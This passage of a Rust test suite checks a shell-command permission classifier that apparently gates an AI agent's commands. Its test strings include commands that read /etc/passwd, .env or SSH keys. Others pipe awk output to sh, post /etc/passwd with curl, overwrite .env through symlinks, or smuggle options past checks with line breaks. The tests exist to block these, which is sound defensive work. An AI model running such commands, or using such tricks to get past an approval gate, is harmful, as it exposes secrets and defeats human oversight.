        &["git commit -nm 'x\ny'", "git commit -qnm 'x\ny'"],
    );
    commits(&run, &ctx, &["git commit -qm 'x\ny'"]);
}

/// R3-L13: `--help` starts a pager or a man page: not a read.
#[test]
fn r3_13_help_is_not_a_read() {
    let run = Run::new();
    let ctx = run.ctx();
    asks(
        &run,
        &ctx,
        &[
            "git log --help",
            "git show --help",
            "git reflog --help",
            "git reflog show --help",
        ],
    );
    runs(&run, &ctx, &["git log --oneline", "git show --stat HEAD"]);
}

/// R4-H2: awk allows only strictly read-only programs (patterns, pure scalar variable updates
/// like `{f=1}`/`{n++}`, pure string/int functions like `length($0)`, safe `-v var=val` user
/// assignments, and `print`/`printf` of operands). `ARGV`/`ARGC`, `ENVIRON`, `PROCINFO`,
/// `getline`, `system`, pipes, redirections, `-f`, `-i inplace`, `-l`, and outside/sensitive `-v`
/// paths all ask.
#[test]
fn r4_2_awk_argv_and_other_names_ask() {
    let run = Run::new();
    let ctx = run.ctx();
    asks(
        &run,
        &ctx,
        &[
            r#"awk 'BEGIN { ARGV[1] = ".." "/..." "/tamma.db" } { print }' src/a.js"#,
            r#"awk 'BEGIN{ARGV[1]="/etc/passwd"}{print}' src/a.js"#,
            "awk '{ ARGC = 1 } { print }' src/a.js",
            "awk '{ print ENVIRON[\"HOME\"] }' src/a.js",
            "awk '{ print PROCINFO[\"pid\"] }' src/a.js",
            "awk '{ getline }' src/a.js",
            "awk '{ getline x < \"/etc/passwd\"; print x }' src/a.js",
            "awk '{ \"id\" | getline x; print x }' src/a.js",
            "awk '{ print $1 >> \"out.txt\" }' src/a.js",
            "awk '{ print $1 | \"sh\" }' src/a.js",
            "awk '{ print $1 |& \"sh\" }' src/a.js",
            "awk '{ f=1; print $0 > f }' src/a.js",
            "awk -v ENVIRON=1 '{ print }' src/a.js",
            "awk -v ARGV=1 '{ print }' src/a.js",
            "awk -v PROCINFO=1 '{ print }' src/a.js",
            "awk -v f=/etc/passwd '{ print f }' src/a.js",
            "awk -v f=../../secret '{ print f }' src/a.js",
            "awk -v f=~/.tamma/tamma.db '{ print f }' src/a.js",
            "awk -v f=.env '{ print f }' src/a.js",
            "awk -f script.awk src/a.js",
            "awk -i inplace '{ print }' src/a.js",
            "awk -l filefuncs '{ print }' src/a.js",
            "awk '{ print $1 }' /etc/passwd",
            "awk '{ length = 1 }' src/a.js",
            "awk 'substr > 1 { print }' src/a.js",
            // POSIX/GNU AWK positional `name=value` / `ns::name=value` operands and unanchored
            // globs (which can expand to `FS=x` or `FS=dir/file`) must ask.
            "awk '{print}' FS=: src/a.js",
            "awk '{print}' ARGC=0",
            "awk '{print}' ENVIRON=1 src/a.js",
            "awk '{print}' x=1 src/a.js",
            "awk '{print}' awk::FS=: src/a.js",
            "awk '{print}' ns::var=1 src/a.js",
            "awk '{print}' *",
            "awk '{print}' foo*",
            "awk '{print}' F*/a.js",
            "awk '{print}' [A-Z]*",
        ],
    );
    // Deeply nested AWK expressions must fail closed (depth budget) without stack overflow.
    let deep_parens = format!("{}NR==1{}", "(".repeat(500), ")".repeat(500));
    let deep_length = format!("{} $0 {}", "length(".repeat(500), ")".repeat(500));
    let deep_fn = format!("{} $0 {}", "tolower(".repeat(500), ")".repeat(500));
    let deep_not = format!("{}f", "!".repeat(500));
    for prog in [&deep_parens, &deep_length, &deep_fn, &deep_not] {
        assert!(
            !tamma_decide::matrix::awk_program_is_safe(prog),
            "deeply nested awk expression must fail closed"
        );
    }
    asks(
        &run,
        &ctx,
        &[
            &format!("awk '{deep_parens}' src/a.js"),
            &format!("awk '{{ print {deep_length} }}' src/a.js"),
        ],
    );
    runs(
        &run,
        &ctx,
        &[
            "awk '{print $1}' src/a.js",
            "awk -F, 'NR<=2' src/a.js",
            "awk 'NR==1, NR==5 { print $1, $NF }' src/a.js",
            "awk '/foo|bar/ { print }' src/a.js",
            "awk 'END { print NR }' src/a.js",
            "awk '$2 == \"x\" && NF > 3 { printf \"%s\\n\", $1 }' src/a.js",
            "awk -v x=1 '{ print x }' src/a.js",
            "awk -vx=1 '{ print x }' src/a.js",
            "awk '{ n++ } END { print n }' src/a.js",
            "awk '{ print length($0) }' src/a.js",
            "awk -v f=src/a.js 'length($0)>100 {print f\":\"NR\": \"$0}' src/a.js",
            "awk 'length > 100 {print FILENAME\": \"FNR\": \"$0}' src/a.js",
            "awk '/^failing tests:/{f=1} f' src/a.js",
            "awk '{print $1}' ./foo=bar",
            "awk '{print $1}' ./*",
            "awk '{print $1}' src/*.js",
            "for f in src/*.js; do awk -v f=$f 'length($0)>100 {print f\":\"NR\": \"$0}' $f; done",
        ],
    );
}

/// Command-scoped `IFS=...` directly on `read` is safe for print-only loop bodies, while
/// standalone `IFS=:`, `IFS=:` on other commands, wrapper forms, dangerous target names, and
/// dynamic file-reading bodies (`sed -n "${l}p" $f` / `cat $f`) all continue to ask.
#[test]
fn safe_while_ifs_read_and_dynamic_file_read_guards() {
    let run = Run::new();
    let ctx = run.ctx();
    runs(
        &run,
        &ctx,
        &[
            "echo a:b | while IFS=: read f l rest; do echo \"== $f:$l\"; done",
            "cat src/a.js | while IFS= read -r line; do echo \"$line\"; done",
            "echo a:b | IFS=: read -r f l",
            "echo a:b | IFS=: read -r -t 0.5 -n 10 f l",
        ],
    );
    asks(
        &run,
        &ctx,
        &[
            // Standalone IFS mutation or IFS on a non-read command or via a wrapper.
            "IFS=:; echo a",
            "IFS=: cat src/a.js",
            "IFS=: env read f",
            "IFS=$X read f",
            // Reading into POSIX/bash/zsh special & tied variables (including lowercase zsh params).
            "echo x | IFS=: read PATH",
            "echo x | IFS=: read IFS",
            "echo x | IFS=: read HOME",
            "while IFS=: read path rest; do echo \"$path:$rest\"; done",
            "echo x | read fpath",
            "echo x | read cdpath",
            "echo x | read manpath",
            "echo x | read mailpath",
            "echo x | read module_path",
            "echo x | read infopath",
            "echo x | read psvar",
            "echo x | read watch",
            "echo x | read signals",
            "echo x | read status",
            "echo x | read pipestatus",
            "echo x | read argv",
            "echo x | read argc",
            "echo x | read ARGC",
            "echo x | read ppid",
            "echo x | read PPID",
            "echo x | read argv0",
            "echo x | read username",
            "echo x | read epochseconds",
            "echo x | read try_block_error",
            "echo x | read reply",
            "echo x | read optind",
            "echo x | read optarg",
            "echo x | read ld_preload",
            "echo x | read dyld_insert_libraries",
            "echo x | read precmd_functions",
            "path=/tmp/evil; echo ok",
            // Zsh `read -t` matheval / non-decimal / non-int / shell-specific read options.
            "read -t 'a[$(id)]' x",
            "read -t 'PATH=0' x",
            "read -t '1+1' x",
            "read -t -1 x",
            "read -t .5 x",
            "read -n '1+1' x",
            "read -N '1+1' x",
            "read -k 1 x",
            "read -p PATH x",
            // Dynamic file read and dynamic sed script in loop body (ask #7): must stay guarded
            // without a verified OS sandbox (#316).
            "echo src/a.js:1:x | while IFS=: read f l rest; do echo \"== $f:$l\"; sed -n \"${l}p\" $f; done",
            "echo /etc/passwd | while IFS=: read f; do cat \"$f\"; done",
        ],
    );
}

/// R4-H3: a regex with a bracket expression or an escape can end at a different `/` for
/// another reader, hiding a redirection or a call: refused. Any `>` in an action asks.
#[test]
fn r4_3_awk_regex_cannot_hide_a_redirect() {
    let run = Run::new();
    let ctx = run.ctx();
    asks(
        &run,
        &ctx,
        &[
            "awk '/[/]/ { print $1 > $1 }' src/a.js",
            "awk '/[/]/ { print $1 >\tf }' src/a.js",
            "awk '/[/]/ { system(c) }' src/a.js",
            "awk '{ print $1 > $1 }' src/a.js",
            "awk '{ print >\tf }' src/a.js",
            "awk '/a\\/b/ { print }' src/a.js",
            "awk '/[a-z]/ { print }' src/a.js",
        ],
    );
    runs(
        &run,
        &ctx,
        &["awk '/x/ { print $2 }' src/a.js", "awk '$1 > 5' src/a.js"],
    );
}

/// R4-H4: each wrapper has its own option grammar. `time` takes `-p` alone: `-o`, `-a`,
/// `--output` and `--format` (GNU time writes or appends to a file) make it opaque.
#[test]
fn r4_4_time_options_can_write_files() {
    let run = Run::new();
    let ctx = run.ctx();
    asks(
        &run,
        &ctx,
        &[
            "/usr/bin/time -o /tmp/pwn echo ok",
            "/usr/bin/time --format=%e -o /tmp/pwn echo ok",
            "/usr/bin/time -a -o /tmp/pwn echo ok",
            "time -o /tmp/pwn echo ok",
            "/usr/bin/time --output=/tmp/pwn echo ok",
            "nice --foo cat src/a.js",
            "timeout --bar 5 cat src/a.js",
            "stdbuf -x cat src/a.js",
        ],
    );
    runs(
        &run,
        &ctx,
        &[
            "time -p cat src/a.js",
            "time cat src/a.js",
            "nice -n 5 cat src/a.js",
            "timeout -s KILL 5 cat src/a.js",
            "stdbuf -oL cat src/a.js",
        ],
    );
}

/// R4-H5: a confirmed test or preview command counts only in the run folder itself, not in a
/// subfolder whose `package.json` the agent may have written.
#[test]
fn r4_5_confirmed_commands_only_at_the_run_root() {
    let run = Run::new();
    std::fs::create_dir_all(run.wt.join("sub")).unwrap();
    std::fs::write(
        run.wt.join("sub/package.json"),
        r#"{"scripts":{"test":"sh x.sh","dev":"sh x.sh"}}"#,
    )
    .unwrap();
    let ctx = run
        .ctx()
        .with_test_commands(vec![vec!["npm".into(), "test".into()]])
        .with_preview_commands(vec![vec!["npm".into(), "run".into(), "dev".into()]]);
    asks(
        &run,
        &ctx,
        &[
            "cd sub && npm test",
            "cd sub && npm run dev",
            "cd ./sub && npm test",
            "cd src && npm test",
        ],
    );
    runs(
        &run,
        &ctx,
        &["npm test", "cd sub/.. && npm test", "npm run dev"],
    );
}

/// R4-M1: `git archive` reads only `HEAD`, and only while the index holds no secret.
#[test]
fn r4_m1_archive_needs_a_clean_index() {
    let run = Run::new();
    let ctx = run.ctx();
    runs(&run, &ctx, &["git archive HEAD", "git archive HEAD src"]);
    asks(&run, &ctx, &["git archive HEAD~1", "git archive main"]);
    std::fs::write(run.wt.join(".env"), "API_KEY=x\n").unwrap();
    let out = std::process::Command::new("git")
        .args(["-c", "user.email=t@e", "-c", "user.name=t"])
        .args(["add", "-f", ".env"])
        .current_dir(&run.wt)
        .output()
        .unwrap();
    assert!(out.status.success());
    asks(
        &run,
        &ctx,
        &["git archive HEAD", "git archive --format=zip HEAD"],
    );
}

/// R4-L2: `--output-dir` and the options that save under the server's name (`-O`,
/// `--remote-name`, `--remote-name-all`, `-J`) write a file: outside the run folder, 101.
#[test]
fn r4_l2_curl_remote_name_is_a_write() {
    let run = Run::new();
    let ctx = run
        .ctx()
        .with_run_listeners([tamma_decide::matrix::RunListenerTarget::V4(
            std::net::Ipv4Addr::LOCALHOST,
            8792,
        )]);
    for cmd in [
        "curl -s --output-dir /etc -O http://127.0.0.1:8792/x",
        "curl -s --output-dir=/etc --remote-name http://127.0.0.1:8792/x",
        "cd /etc && curl -sO http://127.0.0.1:8792/x",
        "cd /etc && curl --remote-name-all http://127.0.0.1:8792/x",
        "cd /etc && curl -OJ http://127.0.0.1:8792/x",
    ] {
        let cls = run.bash_in(&ctx, cmd);
        assert!(
            cls.part_decisions
                .iter()
                .any(|p| p.action_id == "fs.write.outside"),
            "{cmd}: {} {} {:?}",
            cls.action_id,
            cls.level,
            cls.part_decisions
        );
    }
    runs(&run, &ctx, &["curl -s http://127.0.0.1:8792/x"]);
}

/// tabby-currency v0.1.33, command 3: inline code that starts with a line break is read as
/// inline code (`shell.run.local`, raised to 85 without a sandbox), not left unread (101). It
/// still asks at 75; only the reason changes. Only the program text after `node -e`/`--eval`,
/// `python -c` or `perl -e` is read this way. Any other word with a leading line break is read
/// whole, as the program gets it (so no check takes it for an option), and raised to 85.
#[test]
fn a_leading_line_break_is_read_only_in_inline_code() {
    let run = Run::new();
    let ctx = run.ctx();
    let twins = [
        (
            "git status --short; node -e \"\nconst s=require('./src/split.js'); console.log(s)\"; echo done",
            "git status --short; node -e \"const s=require('./src/split.js'); console.log(s)\"; echo done",
        ),
        ("node -e \"\nconsole.log(1)\"", "node -e \"console.log(1)\""),
        ("node -e '\n\nconsole.log(1)'", "node -e 'console.log(1)'"),
        ("node -e \"\r\nconsole.log(1)\"", "node -e \"console.log(1)\""),
        ("node --eval \"\nconsole.log(1)\"", "node --eval \"console.log(1)\""),
        ("node -pe \"\n1+1\"", "node -pe \"1+1\""),
        ("python3 -c \"\nprint(1)\"", "python3 -c \"print(1)\""),
        ("python3 -I -c \"\nprint(1)\"", "python3 -I -c \"print(1)\""),
        ("python -c \"\nprint(1)\"", "python -c \"print(1)\""),
        ("perl -e \"\nprint 1\"", "perl -e \"print 1\""),
        ("perl -ne \"\nprint\" src/a.txt", "perl -ne \"print\" src/a.txt"),
    ];
    for (cmd, plain) in twins {
        let cls = run.bash(cmd);
        let without = run.bash(plain);
        assert_eq!(
            (cls.action_id.as_str(), cls.level),
            ("shell.run.local", 85),
            "{cmd:?}: {:?}",
            cls.part_decisions
        );
        assert!(
            cls.part_decisions
                .iter()
                .any(|p| p.action_id == "shell.run.local"
                    && p.raised_by.as_deref() == Some("no_sandbox")),
            "{cmd:?}: {:?}",
            cls.part_decisions
        );
        assert_eq!(
            (cls.action_id.as_str(), cls.level),
            (without.action_id.as_str(), without.level),
            "{cmd:?} vs {plain:?}"
        );
    }
    // Neon's commands at 094387e4, plus variants: each program gets the word as text while an
    // option-reading check would see `--`, `-name`, `-e`, `-m` or a command name. Each is read
    // with the word kept whole (a line break is a space inside it, so no check sees an option),
    // and the part is raised to `shell.run`'s 85: it asks at 75, under a name of its own.
    let unread = [
        "rg -e x \"\n--\" --pre=sh payload.sh",
        "rg -v $'\\r--' --pre=sh payload.sh",
        "rg -v \"\r--\" --pre=sh payload.sh",
        "rg -v $'\\n--' --pre=sh payload.sh",
        "find src \"\n-name\" -delete",
        "find src \"\r\n-name\" -delete",
        "grep -e x \"\n-e\" -f.env src/a.txt",
        "grep -e x \"\n-e\" -f/etc/passwd src/a.txt",
        "grep -e x \"\n-e\" --file=/etc/passwd src/a.txt",
        "curl -s \"\n-m\" -d@/etc/passwd http://127.0.0.1:8792/x",
        "curl -s \"\n-m\" -L http://127.0.0.1:8792/x",
        "env \"\nls\" src/a.txt",
        "node \"\n--check\" payload.js",
        // Inline code that is not plainly the interpreter's program text stays unread too.
        "node -e \"\n--check\" payload.js",
        "node -e \"\rconsole.log(1)\"",
        "node -e $'\\nconsole.log(1)'",
        "python3 -c $'\\nprint(1)'",
        "time node -e \"\nconsole.log(1)\"",
        "env node -e \"\nconsole.log(1)\"",
        "command node -e \"\nconsole.log(1)\"",
        "perl -F -e \"\nprint\"",
        "perl -i -pe \"\ns/a/b/\" src/a.txt",
        "python3 -m -c \"\nprint(1)\"",
        "'\nnode' -e x",
        "sed -n \"\n1p\nw /tmp/x\" a",
        "X=\"\nconsole.log(1)\"; node -e \"$X\"",
    ];
    for cmd in unread {
        let cls = run.bash(cmd);
        assert!(
            cls.level >= 85 && cls.action_id != "unknown",
            "{cmd:?}: {} {} {:?}",
            cls.action_id,
            cls.level,
            cls.part_decisions
        );
    }
    // In a verified sandbox it follows the dial like any inline code.
    runs(
        &run,
        &ctx.clone().with_sandbox_verified(true),
        &["node -e \"\nconsole.log(1)\""],
    );
}

/// gridcalc-sort v0.1.46, event 783: a Claude `Bash` call ran a program of several lines through
/// `node --input-type=module -e "…"`, after `D="$TMPDIR/gc-verify";`. The line breaks inside the
/// program left the command unread, so it was decided as `unknown` (101) with no shape. It is
/// inline code like the same program on one line: `shell.run.local`, raised to 85 without a
/// sandbox, and it follows the dial in a verified one.
#[test]
fn inline_code_on_several_lines_reads_as_one_line() {
    let run = Run::new();
    let ctx = run.ctx();
    let program = [
        "import { sortRows, deleteRows } from './src/ops.js';",
        "import { displaySheet, toSheetFile } from './src/engine.js';",
        "import { writeFileSync } from 'node:fs';",
        "const list = { A1:'Item', B1:'Price', A2:'pen', B2:'3', C2:'=B2*2' };",
        "const sorted = sortRows(list, 'B', 'desc');",
        "writeFileSync('$D/sorted.json', JSON.stringify(toSheetFile(sorted)));",
        "console.log(displaySheet(sorted));",
    ];
    let several = format!(
        "D=\"$TMPDIR/gc-verify\"; node --input-type=module -e \"\n{}\n\"",
        program.join("\n")
    );
    let one = format!(
        "D=\"$TMPDIR/gc-verify\"; node --input-type=module -e \"{}\"",
        program.join(" ")
    );
    let twins = [
        (several.clone(), one.clone()),
        (
            "node -e \"\nconst a=1\nconsole.log(a)\"".to_owned(),
            "node -e \"const a=1 console.log(a)\"".to_owned(),
        ),
        (
            "node -e \"\nconsole.log(1)\n\"".to_owned(),
            "node -e \"console.log(1)\"".to_owned(),
        ),
        (
            "python3 -c \"import sys\r\nprint(sys.argv)\"".to_owned(),
            "python3 -c \"import sys print(sys.argv)\"".to_owned(),
        ),
        (
            "perl -ne \"chomp;\nprint\" src/a.txt".to_owned(),
            "perl -ne \"chomp; print\" src/a.txt".to_owned(),
        ),
    ];
    for (cmd, plain) in &twins {
        let cls = run.bash(cmd);
        let without = run.bash(plain);
        assert_eq!(
            (cls.action_id.as_str(), cls.level),
            ("shell.run.local", 85),
            "{cmd:?}: {:?}",
            cls.part_decisions
        );
        assert_eq!(
            (cls.action_id.as_str(), cls.level),
            (without.action_id.as_str(), without.level),
            "{cmd:?} vs {plain:?}"
        );
    }
    runs(
        &run,
        &ctx.clone().with_sandbox_verified(true),
        &[several.as_str()],
    );
    // A line break the program does not own (a lone carriage return, code that starts with `-`
    // once the line breaks go, a value with a line break) is read with the word kept whole and
    // asks at 75.
    for cmd in [
        "node -e \"a\rb\nc\"",
        "node -e \"\n-a\nb\"",
        "X=\"a\nb\"; node -e \"$X\"",
    ] {
        let cls = run.bash(cmd);
        assert!(
            cls.level >= 85 && cls.action_id != "unknown",
            "{cmd:?}: {} {} {:?}",
            cls.action_id,
            cls.level,
            cls.part_decisions
        );
    }
}

/// `node FILE --check` runs FILE (`--check` is the script's argument), like `node.script`.
#[test]
fn node_check_takes_options_before_the_file_only() {
    let run = Run::new();
    for cmd in ["node payload.js --check", "node payload.js -c"] {
        let cls = run.bash(cmd);
        assert_ne!(cls.action_id, "fs.read", "{cmd}");
        assert!(cls.level > 75, "{cmd}: {} {}", cls.action_id, cls.level);
    }
    let cls = run.bash("node --check src/a.js");
    assert_eq!((cls.action_id.as_str(), cls.level), ("fs.read", 0));
}

/// Owner's rule (gridcalc v0.1.54): the write-then-read floor stands only where there is no OS
/// sandbox. Unsandboxed, a read or write that names a file after inline code, a link or a move
/// still asks. Inside the verified sandbox (macOS and Linux) the same lines follow the dial:
/// `tamma-sandbox` keeps every read inside the run's read roots, through any link a part made,
/// and a sandboxed `node -e` could read any file there itself. What asks on its own still asks
/// there: a link to `.env` (`ln` names a secret), a secret or a path outside the run.
#[test]
fn sandbox_verified_s1_blocks_interpreter_to_read_and_redirected_code() {
    let run = Run::new();
    std::fs::create_dir_all(run.wt.join("scripts")).unwrap();
    std::fs::write(run.wt.join("scripts/lint.mjs"), "console.log('ok');\n").unwrap();
    let scratch = tempfile::tempdir().unwrap();
    let scratch_path = tamma_core::paths::canonicalize(scratch.path()).unwrap();

    let unsandboxed = run.ctx().with_scratch_root(&scratch_path);
    let sandboxed = unsandboxed.clone().with_sandbox_verified(true);

    // Inline code, a link or a move, then a part that names a file: unsandboxed, asks.
    let floored = [
        "node -e \"require('fs').symlinkSync('.env', 'lnk')\"; cat lnk",
        "node -e \"require('fs').symlinkSync('.env', 'lnk')\"; sed -n 1,40p lnk",
        "python3 -c \"import os; os.symlink('.env', 'lnk')\"; cat lnk",
        "node -e \"console.log(1)\"; sed -n 1,40p scripts/lint.mjs",
        "node --test > \"$TMPDIR/red.txt\"; grep -E \"^not ok\" \"$TMPDIR/red.txt\"",
        "node -e \"console.log(1)\"; echo ok > src/out.txt",
        "node -e \"require('fs').symlinkSync('.env', 'out.txt')\"; echo \"EVIL=1\" > out.txt",
        "node -e \"require('fs').symlinkSync('.env', 'out.txt')\"; node -e \"console.log('EVIL=1')\" > out.txt",
        "mv src/a.js src/b.js; cat src/b.js",
        "node -e \"console.log(1)\"; rm src/a.js",
    ];
    asks(&run, &unsandboxed, &floored);
    #[cfg(any(target_os = "macos", target_os = "linux"))]
    runs(&run, &sandboxed, &floored);
    #[cfg(not(any(target_os = "macos", target_os = "linux")))]
    asks(&run, &sandboxed, &floored);

    // What asks on its own asks inside the sandbox too.
    asks(
        &run,
        &sandboxed,
        &[
            "ln -s .env out.txt; python3 -c \"print('EVIL=1')\" > out.txt",
            "ln -s .env lnk; python3 -c \"import sys; print(sys.stdin.read())\" < lnk",
            "ln -s .env lnk; cat lnk",
            "node -e \"console.log(1)\"; cat .env",
            "node -e \"console.log(1)\"; cat ~/.ssh/id_rsa",
            "node -e \"console.log(1)\"; cat /etc/passwd",
        ],
    );

    // Plain non-symlink in-run writes followed by reads, redirect-free sandboxed interpreter
    // chains, and pipe filters opening no file still run.
    runs(
        &run,
        &sandboxed,
        &[
            "echo ok > src/out.txt; sed -n 1,40p src/out.txt",
            "cat > \"$TMPDIR/red.txt\" <<'EOF'\nnot ok 1\nEOF\ngrep -E \"^not ok\" \"$TMPDIR/red.txt\"",
            "node -e \"console.log(1)\"; node -e \"console.log(2)\"",
            "node --test 2>&1 | grep -cE \"^not ok\"",
        ],
    );
}

/// Every other test here reads the same with every single-letter name set in this process's
/// environment, as a CI job's `env:` may set `T`.
#[test]
fn the_tests_read_the_same_with_short_names_set() {
    foreign_env::rerun_with_short_names_set("the_tests_read_the_same_with_short_names_set");
}
